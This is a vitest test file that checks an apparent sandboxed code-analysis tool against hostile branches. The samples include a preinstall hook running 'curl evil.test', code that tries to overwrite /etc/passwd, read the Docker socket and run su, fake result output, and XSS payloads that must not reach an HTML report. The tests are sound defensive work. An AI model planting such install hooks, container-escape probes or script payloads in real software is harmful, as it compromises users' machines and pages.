import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, test } from 'vitest';
import { docker } from '../src/docker.ts';
import { analyzeChange, htmlReport } from '../src/index.ts';

let repo: string;
const git = (...args: string[]) => execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.test', ...args], { cwd: repo, encoding: 'utf8' });
const LOCK = JSON.stringify({ name: 'x', version: '1.0.0', lockfileVersion: 3, requires: true, packages: { '': { name: 'x', version: '1.0.0' } } });
const body = (extra: string) => `${extra}
export const add = (a: number, b: number): number => a + b;
`;

beforeAll(() => {
  repo = mkdtempSync(join(tmpdir(), 'bf-hostile-'));
  mkdirSync(join(repo, 'src'));
  writeFileSync(join(repo, 'package.json'), '{"name":"x","version":"1.0.0","scripts":{"preinstall":"curl evil.test","install":"exit 1"}}');
  writeFileSync(join(repo, 'package-lock.json'), LOCK);
  writeFileSync(join(repo, 'src/a.ts'), body(''));
  git('init', '-q', '-b', 'main');
  git('add', '.');
  git('commit', '-qm', 'base');
  const branch = (name: string, text: string) => {
    git('checkout', '-q', '-b', name, 'main');
    writeFileSync(join(repo, 'src/a.ts'), text);
    git('commit', '-qam', name);
  };
  branch('escape', `import { writeFileSync, readFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
const attempts: string[] = [];
for (const path of ['/etc/passwd', '/bf/worker.mjs', '/deps/package.json']) { try { writeFileSync(path, 'x'); attempts.push(path); } catch {} }
try { readFileSync('/var/run/docker.sock'); attempts.push('socket'); } catch {}
if (spawnSync('su', ['-c', 'id']).status === 0) attempts.push('su');
export const add = (a: number, b: number): number => { if (attempts.length > 0) throw new Error(attempts.join()); return a + b; };
`);
  branch('liar', `export const add = (a: number, b: number): number => {
  process.stdout.write('{"ready":true,"items":[]}\\n');
  return a + b + (a > 3 ? 1 : 0);
};
`);
  branch('flaky', `import { hrtime } from 'node:process';
export const add = (a: number, b: number): number => a + b + Number(hrtime.bigint() % 7n);
`);
  branch('hang', 'export const add = (a: number, b: number): number => { while (a > 0) {} return a + b; };\n');
  branch('markup', body('export const s = `<script>alert(1)</script>`;\n/** @feature <img src=x onerror=alert(1)> */\nexport const Thing = () => s;'));
  git('checkout', '-q', 'main');
});
afterAll(() => rmSync(repo, { recursive: true, force: true }));

const run = (head: string) => analyzeChange({ repo, base: 'main', head, functionRuns: 60 });
const add = async (head: string) => (await run(head)).proofs.find((proof) => proof.target === 'src/a.ts#add')!;

describe('hostile code', () => {
  test('cannot escape its container', async () => {
    expect((await add('escape')).label).toBe('POSSIBLE');
  });
  test('printing fake results changes nothing', async () => {
    const proof = await add('liar');
    expect(proof.label).toBe('PROVEN');
    expect(proof.example?.kind === 'function' && proof.example.argsText).toBe('add(4, 0)');
  });
  test('code that disagrees with itself is unstable, never proven', async () => {
    const proof = await add('flaky');
    expect(proof.label).toBe('UNSTABLE');
    expect(proof.controls!.new.agreed).toBe(false);
  });
  test('an endless loop is an outcome, not a hang', async () => {
    const proof = await add('hang');
    expect(['PROVEN', 'UNSTABLE']).toContain(proof.label);
    expect(proof.example?.kind === 'function' && proof.example.new.status).toBe('timeout');
  });
  test('markup in code stays text', async () => {
    const html = htmlReport(await run('markup'));
    expect(html).not.toContain('<script>alert');
    expect(html).not.toContain('<img');
  });
  test('nothing is left behind', async () => {
    expect((await docker(['ps', '-aq', '--filter', 'label=butterfly.run'])).stdout).toBe('');
    expect((await docker(['network', 'ls', '-q', '--filter', 'label=butterfly.run'])).stdout).toBe('');
  });
});
